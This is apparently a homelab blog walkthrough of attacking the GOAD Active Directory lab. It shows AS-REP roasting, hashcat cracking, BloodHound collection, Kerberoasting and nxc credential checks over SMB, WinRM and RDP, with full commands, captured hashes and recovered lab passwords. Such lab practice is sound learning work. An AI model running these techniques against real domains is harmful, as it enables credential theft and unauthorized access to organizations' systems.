---
title: GOAD - Attacking Enumerated Users
categories:
  - homelab
tags:
  - active-directory
  - red-team
  - goad
  - homelab
---
Throughout this attack phase, I'll be referencing [Orange Cyberdefense's Active Directory Mindmap](https://orange-cyberdefense.github.io/ocd-mindmaps/img/mindmap_ad_dark_classic_2025.03.excalidraw.svg)


# ASREP - Roasting

I start by blind-asrep roasting both domains with the user file we've created, and get a hit on brandon.stark

```console
$ impacket-GetNPUsers north.sevenkingdoms.local/ -usersfile users.txt -format hashcat
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[-] Kerberos SessionError: KDC_ERR_CLIENT_REVOKED(Clients credentials have been revoked)
[-] User arya.stark doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User sansa.stark doesn't have UF_DONT_REQUIRE_PREAUTH set
$krb5asrep$23$brandon.stark@NORTH.SEVENKINGDOMS.LOCAL:417f55b857fbb55feda0d0347f5a9cb2$2d671ba2f5d4829a1d37a1e19c2af312b0bac3661d98719b646f13d729e70847de48c7c1525a14f93526430f3c56ff584cd661103618c2b61abd091b412
[-] User rickon.stark doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User hodor doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User jon.snow doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User samwell.tarly doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User jeor.mormont doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User sql_svc doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] Kerberos SessionError: KDC_ERR_C_PRINCIPAL_UNKNOWN(Client not found in Kerberos database)
--snip--
```

We can then crack the hash with hashcat

```bash
hashcat -m 18200 asrep-hash /usr/share/wordlists/rockyou.txt 
```

```text
$krb5asrep$23$brandon.stark@NORTH.SEVENKINGDOMS.LOCAL:b3a4d503bf2196817e67349dfa4ebf75555a05280842efff3e9dc3f4446380fbebcfcf5c9a63289299a6e6479f498a2ae4bc77a1b4664480fafc64b8533bc5282672cf4d7e47c149b6e340d7ac5a599743e:iseedeadpeople

Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 18200 (Kerberos 5, etype 23, AS-REP)
Hash.Target......: $krb5asrep$23$brandon.stark@NORTH.SEVENKINGDOMS.LOC...99743e
```


# Valid credentials 


Now that we have valid credentials, we can continue our enumeration of the `north.sevenkingdoms.local` domain. The simplest is to just run bloodhound for both domains

```bash
bloodhound-python -d north.sevenkingdoms.local -u 'brandon.stark@north.sevenkingdoms.local' -p 'iseedeadpeople' -dc winterfell.north.sevenkingdoms.local -ns 192.168.56.11 -c all --zip
```

```bash
bloodhound-python -d sevenkingdoms.local -u 'brandon.stark@north.sevenkingdoms.local' -p 'iseedeadpeople' -dc kingslanding.sevenkingdoms.local -ns 192.168.56.11 -c all --zip
```

```text
INFO: BloodHound.py for BloodHound LEGACY (BloodHound 4.2 and 4.3)
INFO: Found AD domain: north.sevenkingdoms.local
WARNING: Could not find a global catalog server, assuming the primary DC
INFO: Getting TGT for user
INFO: Connecting to LDAP server: winterfell.north.sevenkingdoms.local
INFO: Found 1 domains
INFO: Found 2 domains in the forest
INFO: Found 2 computers
INFO: Connecting to GC LDAP server: winterfell.north.sevenkingdoms.local
INFO: Found 17 users
INFO: Found 51 groups
INFO: Found 3 gpos
INFO: Found 1 ous
INFO: Found 19 containers
INFO: Found 1 trusts
INFO: Starting computer enumeration with 10 workers
INFO: Querying computer: castelblack.north.sevenkingdoms.local
INFO: Querying computer: winterfell.north.sevenkingdoms.local
INFO: Done in 00M 02S
INFO: Compressing output into 20261214172225_bloodhound.zip
```

Now we can take the zip file outputted and put it into our GUI. We are looking for ACL and Delegation misconfigurations, but this will also give us an overview of the system as a whole. 


# Kerberoasting

Since we have a valid user:password, we can try kerberoasting

```bash
impacket-GetUserSPNs -request -dc-ip 192.168.56.11 north.sevenkingdoms.local/brandon.stark:iseedeadpeople
```

```text
$krb5tgs$23$*sansa.stark$NORTH.SEVENKINGDOMS.LOCAL$north...$218e52a3182024f475432e716a193e913b9d9fc3dbef6da80ad10a97...
$krb5tgs$23$*jon.snow$NORTH.SEVENKINGDOMS.LOCAL$north.se...$838b25f6377338665e36e38ee8628a5eff8815eda43f84529754898...
$krb5tgs$23$*sql_svc$NORTH.SEVENKINGDOMS.LOCAL$north.sev...$ba6ed50cd62d7a0c150c8ed7ce1fa3280909f3b406498cbfea4092b...
```

Note that the hashes are all different, meaning they may be using a salt. 

Cracking the passwords reveal the following
```text
jon.snow:iknownothing
sansa.stark:345ertdfg
```

`sql_svc` password is unknown.

# Checking for Access

Now that we have some valid credentials I'll test for generic access to systems via smb, winrm and rdp using nxc

```console
$ nxc smb 192.168.56.10 192.168.56.11 192.168.56.22 -u jon.snow -p iknownothing
SMB  192.168.56.11  445  WINTERFELL    [*] Windows 10 / Server 2019 Build 17763 x64 (name:WINTERFELL)
SMB  192.168.56.22  445  CASTELBLACK   [*] Windows 10 / Server 2019 Build 17763 x64 (name:CASTELBLACK)
SMB  192.168.56.10  445  KINGSLANDING  [*] Windows 10 / Server 2019 Build 17763 x64 (name:KINGSLANDING)
SMB  192.168.56.11  445  WINTERFELL    [+] north.sevenkingdoms.local\jon.snow:iknownothing
SMB  192.168.56.22  445  CASTELBLACK   [+] north.sevenkingdoms.local\jon.snow:iknownothing
SMB  192.168.56.10  445  KINGSLANDING  [-] sevenkingdoms.local\jon.snow:iknownothing STATUS_LOGON_FAILURE

$ nxc winrm 192.168.56.10 192.168.56.11 192.168.56.22 -u jon.snow -p iknownothing
WINRM  192.168.56.11  5985  WINTERFELL    [*] Windows 10 / Server 2019 Build 17763 (name:WINTERFELL)
WINRM  192.168.56.22  5985  CASTELBLACK   [*] Windows 10 / Server 2019 Build 17763 (name:CASTELBLACK)
WINRM  192.168.56.10  5985  KINGSLANDING  [*] Windows 10 / Server 2019 Build 17763 (name:KINGSLANDING)
WINRM  192.168.56.11  5985  WINTERFELL    [-] north.sevenkingdoms.local\jon.snow:iknownothing
WINRM  192.168.56.22  5985  CASTELBLACK   [-] north.sevenkingdoms.local\jon.snow:iknownothing
WINRM  192.168.56.10  5985  KINGSLANDING  [-] sevenkingdoms.local\jon.snow:iknownothing

$ nxc rdp 192.168.56.10 192.168.56.11 192.168.56.22 -u jon.snow -p iknownothing
RDP  192.168.56.11  3389  WINTERFELL    [*] Windows 10 or Windows Server 2016 Build 17763 (name:WINTERFELL)
RDP  192.168.56.22  3389  CASTELBLACK   [*] Windows 10 or Windows Server 2016 Build 17763 (name:CASTELBLACK)
RDP  192.168.56.10  3389  KINGSLANDING  [*] Windows 10 or Windows Server 2016 Build 17763 (name:KINGSLANDING)
RDP  192.168.56.11  3389  WINTERFELL    [+] north.sevenkingdoms.local\jon.snow:iknownothing (Pwn3d!)
RDP  192.168.56.22  3389  CASTELBLACK   [+] north.sevenkingdoms.local\jon.snow:iknownothing (Pwn3d!)
RDP  192.168.56.10  3389  KINGSLANDING  [-] sevenkingdoms.local\jon.snow:iknownothing (STATUS_LOGON_FAILURE)
```

We have RDP access and SMB access to all machines in the `north.sevenkingdoms.local` domain, which applies to the other two users we have credentials to, nice. Testing RDP works as well

![FreeRDP session to winterfell.north.sevenkingdoms.local](/assets/images/goad/rdp-winterfell-access.png)
